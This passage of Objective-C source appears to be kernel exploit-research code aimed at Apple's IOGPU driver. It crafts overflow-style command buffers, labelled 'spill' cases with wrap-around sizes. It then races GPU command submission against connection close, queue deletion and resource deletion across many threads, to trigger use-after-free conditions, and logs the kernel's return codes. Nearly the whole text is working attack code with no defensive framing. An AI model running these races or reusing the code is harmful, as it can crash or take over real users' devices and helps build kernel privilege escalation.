                uint64_t delSc = (uint64_t)cqId;
                io->callMethod(gpuConn, 7, &delSc, 1, NULL, 0, NULL, NULL, NULL, NULL);
            }
            [report appendFormat:@"  IOGPU deep: getters=[s2=0x%x(w=%x,%x,%x),s3=0x%x(0x%llx),s4=0x%x,s5=0x%x,s16=0x%x(0x%llx),s17=0x%x(0x%x),s21=0x%x] sel6(sz=%u,kr=0x%x,qid=%u,shm=0x%llx) sel14(kr=0x%x,nq=%u,shm=0x%llx,reg=0x%lx) sel24=0x%x sel8(t=0x%x,in=%u,out=%u,kr=0x%x,rid=%u) sel25(sz=%u,kr=0x%x,out=0x%llx,agx=[0:%x(0x%x),1:%x(0x%x),2:%x(0x%x),3:%x(0x%x),6:%x(0x%x),7:%x(0x%x)],nqM=[0x%llx,0x%llx,0x%llx],nq=[0x%llx,0x%llx,0x%llx])\n",
             gk2, g2w0, g2w1, g2w2, gk3, gOut3, gk4, gk5, gk16, gOut16, gk17, gOut17, gk21,
             cqHitSz, cqKr, cqId, cqShm, nqKr, nqId, nqOut[0], (unsigned long)nqRegSz, setNqKr,
             resTypeHit, resHitInSz, resHitOutSz, resKr, resId, subHitSz, subKr, subOutSc,
             subAgxKr[0], agxNqSt[0], subAgxKr[1], agxNqSt[1], subAgxKr[2], agxNqSt[2],
             subAgxKr[3], agxNqSt[3], subAgxKr[4], agxNqSt[4], subAgxKr[5], agxNqSt[5],
             nqM0, nqM1, nqM2, nqQ0, nqQ1, nqQ2];
            if (c2Res.count > 0) {
                [report appendFormat:@"  IOGPU cmd_type2: [%@]\n", [c2Res componentsJoinedByString:@", "]];
            }
            if (kcRes.count > 0) {
                [report appendFormat:@"  IOGPU kernel_cmds: [%@]\n", [kcRes componentsJoinedByString:@", "]];
            }
            if (cqHitSz >= 0x408 && subHitSz > 0) {
                const struct { const char *name; uint32_t f28; uint32_t f2c; uint32_t f30; uint32_t cnt15; } spillIso[4] = {
                    { "spill_w10_wrap", 15U, 0x180U,      0U,          0x100U },
                    { "spill_w1_wrap",  15U, 0x7fffff80U, 0U,          0x100U },
                    { "spill_f2c_40m",  15U, 0x40000000U, 0U,          0x10dU },
                    { "spill_f30_wrap", 15U, 0U,          0x7fffff80U, 0x100U }
                };
                NSMutableArray<NSString *> *isoRes = [NSMutableArray array];
                for (int si = 0; si < 4; si++) {
                    [KPLog.shared appendFormat:@"[iokit.selectors] IOGPU %s start", spillIso[si].name];
                    kp_io_connect_t isoConn = 0;
                    if (io->serviceOpen(gpuSvc, mach_task_self(), 1, &isoConn) == KERN_SUCCESS && isoConn) {
                        uint8_t *iCqIn = (uint8_t *)calloc(1, cqHitSz);
                        uint8_t iCqOut[16] = {0};
                        size_t iCqOutSz = sizeof(iCqOut);
                        uint32_t iCqId = 0;
                        if (iCqIn && io->callMethod(isoConn, 6, NULL, 0, iCqIn, cqHitSz, NULL, NULL, iCqOut, &iCqOutSz) == KERN_SUCCESS) {
                            memcpy(&iCqId, iCqOut, 4);
                        }
                        if (iCqIn) free(iCqIn);
                        uint64_t iNqArgs[2] = { 0x1000ULL, 1ULL };
                        uint64_t iNqOut[2] = {0}; size_t iNqOutSz = sizeof(iNqOut);
                        kern_return_t iNqKr = io->callMethod(isoConn, 14, iNqArgs, 2, NULL, 0, NULL, NULL, iNqOut, &iNqOutSz);
                        uint32_t iNqId = (iNqKr == KERN_SUCCESS) ? (uint32_t)(iNqOut[1] & 0xffffffffULL) : 0;
                        if (iCqId != 0 && iNqId != 0) {
                            uint64_t iSnq[2] = { (uint64_t)iCqId, (uint64_t)iNqId };
                            io->callMethod(isoConn, 24, iSnq, 2, NULL, 0, NULL, NULL, NULL, NULL);
                        }
                        uint64_t iSArgs[2] = { 0x4000, 0 };
                        uint64_t iCmdShm[2] = {0}, iSegShm[2] = {0};
                        size_t iCmdSz = sizeof(iCmdShm), iSegSz = sizeof(iSegShm);
                        kern_return_t iC1 = io->callMethod(isoConn, 12, iSArgs, 2, NULL, 0, NULL, NULL, iCmdShm, &iCmdSz);
                        kern_return_t iC2 = io->callMethod(isoConn, 12, iSArgs, 2, NULL, 0, NULL, NULL, iSegShm, &iSegSz);
                        if (iCqId != 0 && iC1 == KERN_SUCCESS && iC2 == KERN_SUCCESS &&
                            KPSafeZeroRegion((vm_address_t)iCmdShm[0], 0x1000) &&
                            KPSafeZeroRegion((vm_address_t)iSegShm[0], 0x200)) {
                            uint32_t sliceBytes = 0x9a8U;
                            uint32_t ctype = 1U;
                            uint32_t totalBytes = 8U + 0xc0U + sliceBytes;
                            uint32_t *ac = (uint32_t *)(uintptr_t)iCmdShm[0];
                            ac[0] = 0x10000U;
                            ac[1] = totalBytes;
                            uint8_t *desc = (uint8_t *)(uintptr_t)(iCmdShm[0] + 8);
                            memcpy(desc + 0x9c, &sliceBytes, 4);
                            memcpy(desc + 0xa0, &ctype, 4);
                            uint8_t *cmdData = desc + 0xc0;
                            uint32_t one = 1U, noRes = 0xffffffffU, tgSz = 64U;
                            memcpy(cmdData + 0x00, &one, 4);
                            memcpy(cmdData + 0x24c, &noRes, 4);
                            memcpy(cmdData + 0x254, &noRes, 4);
                            memcpy(cmdData + 0x638, &noRes, 4);
                            memcpy(cmdData + 0x640, &noRes, 4);
                            memcpy(cmdData + 0x234, &tgSz, 4);
                            uint32_t dims[24] = {
                                64U, 64U, 1U, 1U, 1U, 1U, 1U, 1U,
                                1U,  1U,  1U, 1U, 1U, 1U, 1U, 1U,
                                1U,  1U,  1U, 1U, 8U, 8U, 1U, 1U
                            };
                            memcpy(cmdData + 0x818, dims, sizeof(dims));
                            cmdData[0x240] |= 0x01U;
                            cmdData[0x7b8] |= 0x01U;
                            cmdData[0x888] |= 0x01U;
                            memcpy(cmdData + 0xc8 + 0x28, &spillIso[si].f28, 4);
                            memcpy(cmdData + 0xc8 + 0x2c, &spillIso[si].f2c, 4);
                            memcpy(cmdData + 0xc8 + 0x30, &spillIso[si].f30, 4);
                            uint32_t *c1Counts = (uint32_t *)(cmdData + 0xc8 + 0x34);
                            c1Counts[15] = spillIso[si].cnt15;
                            uint32_t *iSeg = (uint32_t *)(uintptr_t)iSegShm[0];
                            iSeg[0] = 1; iSeg[2] = 1; iSeg[6] = 0; iSeg[7] = totalBytes;
                            uint8_t *iCbIn = (uint8_t *)calloc(1, subHitSz);
                            uint32_t iCmdShmId = (uint32_t)(iCmdShm[1] >> 32);
                            uint32_t iSegShmId = (uint32_t)(iSegShm[1] >> 32);
                            if (iCbIn) {
                                memcpy(iCbIn + 0, &iCmdShmId, 4);
                                memcpy(iCbIn + 4, &iSegShmId, 4);
                                memcpy(iCbIn + 16, &totalBytes, 4);
                                uint32_t prevTail = (iNqKr == KERN_SUCCESS && iNqOut[0]) ? ((const volatile uint32_t *)(uintptr_t)iNqOut[0])[2] : 0;
                                uint64_t iSc25[4] = { (uint64_t)iCqId, 0, 1, (uint64_t)subHitSz };
                                uint32_t iOc25 = 1; uint64_t iOut25 = 0;
                                kern_return_t iR25 = io->callMethod(isoConn, 25, iSc25, 4, iCbIn, subHitSz, &iOut25, &iOc25, NULL, NULL);
                                usleep(30000);
                                uint32_t iTail = 0, iSt0 = 0xffffffffU, iSt1 = 0xffffffffU;
                                if (iNqKr == KERN_SUCCESS && iNqOut[0]) {
                                    KPReadIODataQueueEntries(iNqOut[0], prevTail, &iTail, NULL, &iSt0, &iSt1, NULL, NULL);
                                }
                                [isoRes addObject:[NSString stringWithFormat:@"%s=0x%x(st=0x%x/0x%x,tail=0x%x)",
                                                   spillIso[si].name, iR25, iSt0, iSt1, iTail]];
                                free(iCbIn);
                            }
                        }
                        uint32_t io1 = 0, io2 = 0;
                        KPQueryRegionTopObjID((vm_address_t)iCmdShm[0], &io1, NULL);
                        KPQueryRegionTopObjID((vm_address_t)iSegShm[0], &io2, NULL);
                        KPReleaseIOGPUShmem(io, isoConn, (vm_address_t)iCmdShm[0], iCmdShm[1], 0x4000, io1);
                        KPReleaseIOGPUShmem(io, isoConn, (vm_address_t)iSegShm[0], iSegShm[1], 0x4000, io2);
                        if (iNqKr == KERN_SUCCESS && iNqId != 0) {
                            uint64_t delNq = (uint64_t)iNqId;
                            io->callMethod(isoConn, 15, &delNq, 1, NULL, 0, NULL, NULL, NULL, NULL);
                        }
                        if (iCqId != 0) {
                            uint64_t delCq = (uint64_t)iCqId;
                            io->callMethod(isoConn, 7, &delCq, 1, NULL, 0, NULL, NULL, NULL, NULL);
                        }
                        io->serviceClose(isoConn);
                    }
                }
                if (isoRes.count > 0) {
                    [report appendFormat:@"  IOGPU spill_iso: [%@]\n", [isoRes componentsJoinedByString:@", "]];
                }

                // Bounded 16x concurrent IOGPUCommandQueue submit (sel=25 kc_sleep2) vs IOServiceClose (8x) / sel=7+close (8x) (IOGPUFamily old#1040)
                {
                    int srClsOk = 0, srClsInv = 0, srClsErr = 0;
                    int srDelOk = 0, srDelInv = 0, srDelErr = 0, srDelBurstOk = 0, srDelBurstMax = 0, srDelBurstInv = 0, srDelBurstErr = 0, srDel7ErrCnt = 0;
                    int cqOnlyOk = 0, cqOnlyBurst = 0, cqOnlyErr = 0;
                    kern_return_t srFirstClsErr = KERN_SUCCESS, srFirstDelErr = KERN_SUCCESS, srPostDelKr = KERN_SUCCESS, srDel7FirstErr = KERN_SUCCESS, srDelBurstFirstErr = KERN_SUCCESS, cqOnlyFirstErr = KERN_SUCCESS;
                    dispatch_queue_t sQ = dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0);
                    dispatch_group_t sGrp = dispatch_group_create();
                    for (int sri = 0; sri < 24; sri++) {
                        kp_io_connect_t sConn = 0;
                        if (io->serviceOpen(gpuSvc, mach_task_self(), 1, &sConn) != KERN_SUCCESS || !sConn) continue;
                        uint8_t *sCqIn = (uint8_t *)calloc(1, cqHitSz);
                        uint8_t sCqOut[16] = {0};
                        size_t sCqOutSz = sizeof(sCqOut);
                        uint32_t sCqId = 0;
                        if (sCqIn && io->callMethod(sConn, 6, NULL, 0, sCqIn, cqHitSz, NULL, NULL, sCqOut, &sCqOutSz) == KERN_SUCCESS) {
                            memcpy(&sCqId, sCqOut, 4);
                        }
                        if (sCqIn) free(sCqIn);
                        uint64_t sNqArgs[2] = { 0x1000ULL, 1ULL };
                        uint64_t sNqOut[2] = {0};
                        size_t sNqOutSz = sizeof(sNqOut);
                        kern_return_t sNqKr = io->callMethod(sConn, 14, sNqArgs, 2, NULL, 0, NULL, NULL, sNqOut, &sNqOutSz);
                        uint32_t sNqId = (sNqKr == KERN_SUCCESS) ? (uint32_t)(sNqOut[1] & 0xffffffffULL) : 0;
                        if (sCqId != 0 && sNqId != 0) {
                            uint64_t sSnq[2] = { (uint64_t)sCqId, (uint64_t)sNqId };
                            io->callMethod(sConn, 24, sSnq, 2, NULL, 0, NULL, NULL, NULL, NULL);
                        }
                        uint64_t sSArgs[2] = { 0x4000, 0 };
                        uint64_t sCmdShm[2] = {0}, sSegShm[2] = {0};
                        size_t sCmdSz = sizeof(sCmdShm), sSegSz = sizeof(sSegShm);
                        kern_return_t sC1 = io->callMethod(sConn, 12, sSArgs, 2, NULL, 0, NULL, NULL, sCmdShm, &sCmdSz);
                        kern_return_t sC2 = io->callMethod(sConn, 12, sSArgs, 2, NULL, 0, NULL, NULL, sSegShm, &sSegSz);
                        if (sCqId != 0 && sC1 == KERN_SUCCESS && sC2 == KERN_SUCCESS &&
                            KPSafeZeroRegion((vm_address_t)sCmdShm[0], 0x1000) &&
                            KPSafeZeroRegion((vm_address_t)sSegShm[0], 0x200)) {
                            uint8_t *sBase = (uint8_t *)(uintptr_t)sCmdShm[0];
                            uint32_t kId = 2U, kSz = 0x10U;
                            uint64_t kMs = 2ULL;
                            memcpy(sBase + 0, &kId, 4);
                            memcpy(sBase + 4, &kSz, 4);
                            memcpy(sBase + 8, &kMs, 8);
                            uint32_t *sSeg = (uint32_t *)(uintptr_t)sSegShm[0];
                            sSeg[0] = 1;
                            sSeg[2] = 1U;
                            sSeg[3] = 0xC0000001U;
                            sSeg[4] = 0U;
                            sSeg[5] = kSz;
                            uint8_t *sCbIn = (uint8_t *)calloc(1, subHitSz);
                            if (sCbIn) {
                                uint32_t sCmdId = (uint32_t)(sCmdShm[1] >> 32);
                                uint32_t sSegId = (uint32_t)(sSegShm[1] >> 32);
                                memcpy(sCbIn + 0, &sCmdId, 4);
                                memcpy(sCbIn + 4, &sSegId, 4);
                                memcpy(sCbIn + 16, &kSz, 4);
                                kern_return_t sRetKr = mach_port_mod_refs(mach_task_self(), sConn, MACH_PORT_RIGHT_SEND, 1);
                                __block atomic_int sGate = 0;
                                __block kern_return_t thSubKr = KERN_FAILURE, thBurstFirstErr = KERN_SUCCESS;
                                __block int thBurstOk = 0, thBurstInv = 0, thBurstErr = 0;
                                dispatch_group_async(sGrp, sQ, ^{
                                    uint64_t sSc25[4] = { (uint64_t)sCqId, 0, 1, (uint64_t)subHitSz };
                                    uint32_t sOc25 = 1;
                                    uint64_t sOut25 = 0;
                                    atomic_store_explicit(&sGate, 1, memory_order_release);
                                    while (atomic_load_explicit(&sGate, memory_order_acquire) < 2) {
                                    }
                                    const int srDelays[6] = { 0, 0, 1, 1, 2, 3 };
                                    int sDelay = srDelays[(sri >> 1) % 6];
                                    if (sDelay > 0) usleep((useconds_t)sDelay);
                                    for (int qbi = 0; qbi < 8; qbi++) {
                                        kern_return_t bkr = io->callMethod(sConn, 25, sSc25, 4, sCbIn, subHitSz, &sOut25, &sOc25, NULL, NULL);
                                        if (qbi == 0) thSubKr = bkr;
                                        if (bkr == KERN_SUCCESS) thBurstOk++;
                                        else if (bkr == (kern_return_t)0x10000003 || bkr == (kern_return_t)0x10000004 || bkr == (kern_return_t)0xe00002c0) thBurstInv++;
                                        else { if (thBurstErr == 0) thBurstFirstErr = bkr; thBurstErr++; }
                                    }
                                });
                                while (atomic_load_explicit(&sGate, memory_order_acquire) < 1) {
                                }
                                atomic_store_explicit(&sGate, 2, memory_order_release);
                                int closeStagger = ((sri >> 1) & 3) * 2 + 1;
                                if ((sri & 1) && closeStagger > 0) usleep((useconds_t)closeStagger);
                                kern_return_t del7Kr = KERN_SUCCESS;
                                if (sri & 1) {
                                    uint64_t delSCq = (uint64_t)sCqId;
                                    del7Kr = io->callMethod(sConn, 7, &delSCq, 1, NULL, 0, NULL, NULL, NULL, NULL);
                                    const int delGaps[4] = { 0, 2, 4, 8 };
                                    int delCloseGap = delGaps[(sri >> 1) & 3];
                                    if (delCloseGap > 0) usleep((useconds_t)delCloseGap);
                                    io->serviceClose(sConn);
                                } else {
                                    io->serviceClose(sConn);
                                }
                                dispatch_group_wait(sGrp, DISPATCH_TIME_FOREVER);
                                if (sri == 1) {
                                    uint64_t pSc25[4] = { (uint64_t)sCqId, 0, 1, (uint64_t)subHitSz };
                                    uint32_t pOc25 = 1; uint64_t pOut25 = 0;
                                    srPostDelKr = io->callMethod(sConn, 25, pSc25, 4, sCbIn, subHitSz, &pOut25, &pOc25, NULL, NULL);
                                }
                                if (sRetKr == KERN_SUCCESS) {
                                    mach_port_deallocate(mach_task_self(), sConn);
                                }
                                if (sri & 1) {
                                    srDelBurstOk += thBurstOk;
                                    if (thBurstOk > srDelBurstMax) srDelBurstMax = thBurstOk;
                                    srDelBurstInv += thBurstInv;
                                    if (thBurstErr > 0 && srDelBurstErr == 0) srDelBurstFirstErr = thBurstFirstErr;
                                    srDelBurstErr += thBurstErr;
                                    if (del7Kr != KERN_SUCCESS) { if (srDel7ErrCnt == 0) srDel7FirstErr = del7Kr; srDel7ErrCnt++; }
                                    if (thSubKr == KERN_SUCCESS) srDelOk++;
                                    else if (thSubKr == (kern_return_t)0x10000003 || thSubKr == (kern_return_t)0x10000004 || thSubKr == (kern_return_t)0xe00002c0) srDelInv++;
                                    else { if (srDelErr == 0) srFirstDelErr = thSubKr; srDelErr++; }
                                } else {
                                    if (thSubKr == KERN_SUCCESS) srClsOk++;
                                    else if (thSubKr == (kern_return_t)0x10000003 || thSubKr == (kern_return_t)0x10000004 || thSubKr == (kern_return_t)0xe00002c0) srClsInv++;
                                    else { if (srClsErr == 0) srFirstClsErr = thSubKr; srClsErr++; }
                                }
                                free(sCbIn);
                            } else {
                                io->serviceClose(sConn);
                            }
                        } else {
                            io->serviceClose(sConn);
                        }
                        uint32_t so1 = 0, so2 = 0;
                        KPQueryRegionTopObjID((vm_address_t)sCmdShm[0], &so1, NULL);
                        KPQueryRegionTopObjID((vm_address_t)sSegShm[0], &so2, NULL);
                        KPDeallocateIfSameObj((vm_address_t)sCmdShm[0], 0x4000, so1);
                        KPDeallocateIfSameObj((vm_address_t)sSegShm[0], 0x4000, so2);
                        if (sNqKr == KERN_SUCCESS && sNqOut[0]) {
                            uint32_t snqo = 0;
                            KPQueryRegionTopObjID((vm_address_t)sNqOut[0], &snqo, NULL);
                            KPDeallocateIfSameObj((vm_address_t)sNqOut[0], 0x8000, snqo);
                        }
                    }
                    // Also race sel=25 burst against sel=7 (delete queue) on open sConn without IOServiceClose
                    for (int cqi = 0; cqi < 8; cqi++) {
                        kp_io_connect_t qConn = 0;
                        if (io->serviceOpen(gpuSvc, mach_task_self(), 1, &qConn) != KERN_SUCCESS || !qConn) continue;
                        uint8_t *qCqIn = (uint8_t *)calloc(1, cqHitSz);
                        uint8_t qCqOut[16] = {0}; size_t qCqOutSz = sizeof(qCqOut); uint32_t qCqId = 0;
                        if (qCqIn && io->callMethod(qConn, 6, NULL, 0, qCqIn, cqHitSz, NULL, NULL, qCqOut, &qCqOutSz) == KERN_SUCCESS) {
                            memcpy(&qCqId, qCqOut, 4);
                        }
                        if (qCqIn) free(qCqIn);
                        uint64_t qNqArgs[2] = { 0x1000ULL, 1ULL }; uint64_t qNqOut[2] = {0}; size_t qNqSz = sizeof(qNqOut);
                        kern_return_t qNqKr = io->callMethod(qConn, 14, qNqArgs, 2, NULL, 0, NULL, NULL, qNqOut, &qNqSz);
                        uint32_t qNqId = (qNqKr == KERN_SUCCESS) ? (uint32_t)(qNqOut[1] & 0xffffffffULL) : 0;
                        if (qCqId && qNqId) {
                            uint64_t qSnq[2] = { (uint64_t)qCqId, (uint64_t)qNqId };
                            io->callMethod(qConn, 24, qSnq, 2, NULL, 0, NULL, NULL, NULL, NULL);
                        }
                        uint64_t qSArgs[2] = { 0x4000, 0 }; uint64_t qCmd[2] = {0}, qSeg[2] = {0}; size_t qCmdSz = sizeof(qCmd), qSegSz = sizeof(qSeg);
                        kern_return_t qC1 = io->callMethod(qConn, 12, qSArgs, 2, NULL, 0, NULL, NULL, qCmd, &qCmdSz);
                        kern_return_t qC2 = io->callMethod(qConn, 12, qSArgs, 2, NULL, 0, NULL, NULL, qSeg, &qSegSz);
                        if (qCqId && qC1 == KERN_SUCCESS && qC2 == KERN_SUCCESS && qCmd[0] && qSeg[0]) {
                            uint8_t *qBase = (uint8_t *)(uintptr_t)qCmd[0];
                            memset(qBase, 0, 0x1000);
                            uint32_t kId = 2U, kSz = 0x10U; uint64_t kMs = 2ULL;
                            memcpy(qBase + 0, &kId, 4); memcpy(qBase + 4, &kSz, 4); memcpy(qBase + 8, &kMs, 8);
                            uint32_t *qSegP = (uint32_t *)(uintptr_t)qSeg[0];
                            memset(qSegP, 0, 0x200); qSegP[0] = 1; qSegP[2] = 1U; qSegP[3] = 0xC0000001U; qSegP[4] = 0U; qSegP[5] = kSz;
                            uint8_t *qCbIn = (uint8_t *)calloc(1, subHitSz);
                            if (qCbIn) {
                                uint32_t qCmdId = (uint32_t)(qCmd[1] >> 32), qSegId = (uint32_t)(qSeg[1] >> 32);
                                memcpy(qCbIn + 0, &qCmdId, 4); memcpy(qCbIn + 4, &qSegId, 4); memcpy(qCbIn + 16, &kSz, 4);
                                __block atomic_int qGate = 0;
                                __block int qOk = 0, qErr = 0;
                                __block kern_return_t qFirstE = KERN_SUCCESS, q0Kr = KERN_FAILURE;
                                dispatch_group_async(sGrp, sQ, ^{
                                    uint64_t sc25[4] = { (uint64_t)qCqId, 0, 1, (uint64_t)subHitSz };
                                    uint32_t oc25 = 1; uint64_t out25 = 0;
                                    atomic_store_explicit(&qGate, 1, memory_order_release);
                                    while (atomic_load_explicit(&qGate, memory_order_acquire) < 2) {}
                                    for (int bi = 0; bi < 8; bi++) {
                                        kern_return_t bkr = io->callMethod(qConn, 25, sc25, 4, qCbIn, subHitSz, &out25, &oc25, NULL, NULL);
                                        if (bi == 0) q0Kr = bkr;
                                        if (bkr == KERN_SUCCESS) qOk++;
                                        else { if (qErr == 0) qFirstE = bkr; qErr++; }
                                    }
                                });
                                while (atomic_load_explicit(&qGate, memory_order_acquire) < 1) {}
                                atomic_store_explicit(&qGate, 2, memory_order_release);
                                usleep((useconds_t)(cqi & 3));
                                uint64_t dq = (uint64_t)qCqId;
                                io->callMethod(qConn, 7, &dq, 1, NULL, 0, NULL, NULL, NULL, NULL);
                                dispatch_group_wait(sGrp, DISPATCH_TIME_FOREVER);
                                if (q0Kr == KERN_SUCCESS) cqOnlyOk++;
                                cqOnlyBurst += qOk;
                                if (qErr > 0 && cqOnlyErr == 0) cqOnlyFirstErr = qFirstE;
                                cqOnlyErr += qErr;
                                free(qCbIn);
                            }
                        }
                        io->serviceClose(qConn);
                        uint32_t qo1 = 0, qo2 = 0;
                        KPQueryRegionTopObjID((vm_address_t)qCmd[0], &qo1, NULL);
                        KPQueryRegionTopObjID((vm_address_t)qSeg[0], &qo2, NULL);
                        KPDeallocateIfSameObj((vm_address_t)qCmd[0], 0x4000, qo1);
                        KPDeallocateIfSameObj((vm_address_t)qSeg[0], 0x4000, qo2);
                        if (qNqKr == KERN_SUCCESS && qNqOut[0]) {
                            uint32_t qnqo = 0;
                            KPQueryRegionTopObjID((vm_address_t)qNqOut[0], &qnqo, NULL);
                            KPDeallocateIfSameObj((vm_address_t)qNqOut[0], 0x8000, qnqo);
                        }
                    }
                    // Also race sel=25 (cmd_id=16 UpdateMappings) against sel=9 (delete_resource) on open mConn
                    [KPLog.shared append:@"[iokit.selectors] IOGPU mapRace24 start"];
                    int mapOk = 0, mapErr = 0, mapS9Err = 0, mapNzSt = 0;
                    kern_return_t mapFirstErr = KERN_SUCCESS, mapS9FirstErr = KERN_SUCCESS;
                    uint32_t mapFirstNzSt = 0;
                    if (resHitInSz >= 88 && resHitInSz <= 256) {
                        kp_io_connect_t mConn = 0;
                        if (io->serviceOpen(gpuSvc, mach_task_self(), 1, &mConn) == KERN_SUCCESS && mConn) {
                            uint8_t *mCqIn = (uint8_t *)calloc(1, cqHitSz);
                            uint8_t mCqOut[16] = {0}; size_t mCqOutSz = sizeof(mCqOut); uint32_t mCqId = 0;
                            if (mCqIn && io->callMethod(mConn, 6, NULL, 0, mCqIn, cqHitSz, NULL, NULL, mCqOut, &mCqOutSz) == KERN_SUCCESS) {
                                memcpy(&mCqId, mCqOut, 4);
                            }
                            if (mCqIn) free(mCqIn);
                            uint64_t mNqArgs[2] = { 0x1000ULL, 1ULL }; uint64_t mNqOut[2] = {0}; size_t mNqSz = sizeof(mNqOut);
                            kern_return_t mNqKr = io->callMethod(mConn, 14, mNqArgs, 2, NULL, 0, NULL, NULL, mNqOut, &mNqSz);
                            uint32_t mNqId = (mNqKr == KERN_SUCCESS) ? (uint32_t)(mNqOut[1] & 0xffffffffULL) : 0;
                            if (mCqId && mNqId) {
                                uint64_t mSnq[2] = { (uint64_t)mCqId, (uint64_t)mNqId };
                                io->callMethod(mConn, 24, mSnq, 2, NULL, 0, NULL, NULL, NULL, NULL);
                            }
                            uint64_t mSArgs[2] = { 0x4000, 0 }; uint64_t mCmd[2] = {0}, mSeg[2] = {0}; size_t mCmdSz = sizeof(mCmd), mSegSz = sizeof(mSeg);
                            kern_return_t mC1 = io->callMethod(mConn, 12, mSArgs, 2, NULL, 0, NULL, NULL, mCmd, &mCmdSz);
                            kern_return_t mC2 = io->callMethod(mConn, 12, mSArgs, 2, NULL, 0, NULL, NULL, mSeg, &mSegSz);
                            uint8_t *mResIn = (uint8_t *)calloc(1, 256);
                            uint8_t *mResOut = (uint8_t *)calloc(1, 4096);
                            uint8_t *mCbIn = (uint8_t *)calloc(1, subHitSz);
                            if (mCqId && mC1 == KERN_SUCCESS && mC2 == KERN_SUCCESS && mCmd[0] && mSeg[0] && mResIn && mResOut && mCbIn) {
                                for (int mi = 0; mi < 24; mi++) {
                                    memset(mResIn, 0, 256);
                                    memset(mResOut, 0, 4096);
                                    uint32_t rType = 0U, rFlags = 0x400U;
                                    uint64_t rSz = 16384ULL;
                                    memcpy(mResIn + 0, &rType, 4);
                                    memcpy(mResIn + 0x14, &rFlags, 4);
                                    memcpy(mResIn + 0x28, &rSz, 8);
                                    memcpy(mResIn + 0x48, &rSz, 8);
                                    memcpy(mResIn + 0x50, &rSz, 8);
                                    size_t mRo = 4096;
                                    uint32_t mResId = 0;
                                    if (io->callMethod(mConn, 8, NULL, 0, mResIn, resHitInSz, NULL, NULL, mResOut, &mRo) == KERN_SUCCESS) {
                                        memcpy(&mResId, mResOut + 0x24, 4);
                                        if (mResId == 0) memcpy(&mResId, mResOut, 4);
                                    }
                                    if (!mResId) continue;
                                    uint8_t *mBase = (uint8_t *)(uintptr_t)mCmd[0];
                                    memset(mBase, 0, 0x1000);
                                    uint32_t id16 = 16U, sz16 = 0x24U, src16 = 0U, cnt16 = 1U;
                                    uint32_t e16[4] = { 1U, 0U, 1U, 0U };
                                    memcpy(mBase + 0, &id16, 4); memcpy(mBase + 4, &sz16, 4);
                                    memcpy(mBase + 8, &src16, 4); memcpy(mBase + 12, &mResId, 4);
                                    memcpy(mBase + 16, &cnt16, 4); memcpy(mBase + 20, e16, sizeof(e16));
                                    uint32_t id17 = 17U, sz17 = 0x28U;
                                    memcpy(mBase + sz16 + 0, &id17, 4); memcpy(mBase + sz16 + 4, &sz17, 4);
                                    memcpy(mBase + sz16 + 8, &mResId, 4); memcpy(mBase + sz16 + 12, &mResId, 4);
                                    uint64_t cpLen17 = 64ULL;
                                    memcpy(mBase + sz16 + 32, &cpLen17, 8);
                                    uint32_t totalMapSz = sz16 + sz17;
                                    uint32_t *mSegP = (uint32_t *)(uintptr_t)mSeg[0];
                                    memset(mSegP, 0, 0x200);
                                    mSegP[0] = 1; mSegP[2] = 1U; mSegP[3] = 0xC0000001U; mSegP[4] = 0U; mSegP[5] = totalMapSz;
                                    uint32_t mCmdId = (uint32_t)(mCmd[1] >> 32), mSegId = (uint32_t)(mSeg[1] >> 32);
                                    memset(mCbIn, 0, subHitSz);
                                    memcpy(mCbIn + 0, &mCmdId, 4); memcpy(mCbIn + 4, &mSegId, 4); memcpy(mCbIn + 16, &totalMapSz, 4);
                                    uint32_t prevTailM = (mNqKr == KERN_SUCCESS && mNqOut[0]) ? ((const volatile uint32_t *)(uintptr_t)mNqOut[0])[2] : 0;
                                    __block atomic_int mGate = 0;
                                    __block kern_return_t mSubKr = KERN_FAILURE;
                                    dispatch_group_async(sGrp, sQ, ^{
                                        uint64_t sc25m[4] = { (uint64_t)mCqId, 0, 1, (uint64_t)subHitSz };
                                        uint32_t oc25m = 1; uint64_t out25m = 0;
                                        atomic_store_explicit(&mGate, 1, memory_order_release);
                                        while (atomic_load_explicit(&mGate, memory_order_acquire) < 2) {}
                                        mSubKr = io->callMethod(mConn, 25, sc25m, 4, mCbIn, subHitSz, &out25m, &oc25m, NULL, NULL);
                                    });
                                    while (atomic_load_explicit(&mGate, memory_order_acquire) < 1) {}
                                    atomic_store_explicit(&mGate, 2, memory_order_release);
                                    int mDelay = mi % 6;
                                    if (mDelay > 0) usleep((useconds_t)mDelay);
                                    uint64_t delResArg = (uint64_t)mResId;
                                    kern_return_t delResKr = io->callMethod(mConn, 9, &delResArg, 1, NULL, 0, NULL, NULL, NULL, NULL);
                                    dispatch_group_wait(sGrp, DISPATCH_TIME_FOREVER);
                                    usleep(1000);
                                    if (mSubKr == KERN_SUCCESS) mapOk++;
                                    else { if (mapErr == 0) mapFirstErr = mSubKr; mapErr++; }
                                    if (delResKr != KERN_SUCCESS) { if (mapS9Err == 0) mapS9FirstErr = delResKr; mapS9Err++; }
                                    if (mNqKr == KERN_SUCCESS && mNqOut[0]) {
                                        uint32_t st0M = 0;
                                        KPReadIODataQueueEntries(mNqOut[0], prevTailM, NULL, NULL, &st0M, NULL, NULL, NULL);
                                        if (st0M != 0) { if (mapNzSt == 0) mapFirstNzSt = st0M; mapNzSt++; }
                                    }
                                }
                            }
                            if (mResIn) free(mResIn);
                            if (mResOut) free(mResOut);
                            if (mCbIn) free(mCbIn);
                            if (mCqId) {
                                uint64_t dmCq = (uint64_t)mCqId;
                                io->callMethod(mConn, 7, &dmCq, 1, NULL, 0, NULL, NULL, NULL, NULL);
                            }
                            io->serviceClose(mConn);
                            uint32_t mo1 = 0, mo2 = 0;
                            KPQueryRegionTopObjID((vm_address_t)mCmd[0], &mo1, NULL);
                            KPQueryRegionTopObjID((vm_address_t)mSeg[0], &mo2, NULL);
                            KPDeallocateIfSameObj((vm_address_t)mCmd[0], 0x4000, mo1);
                            KPDeallocateIfSameObj((vm_address_t)mSeg[0], 0x4000, mo2);
                            if (mNqKr == KERN_SUCCESS && mNqOut[0]) {
                                uint32_t mnqo = 0;
                                KPQueryRegionTopObjID((vm_address_t)mNqOut[0], &mnqo, NULL);
                                KPDeallocateIfSameObj((vm_address_t)mNqOut[0], 0x8000, mnqo);
                            }
                        }
                    }
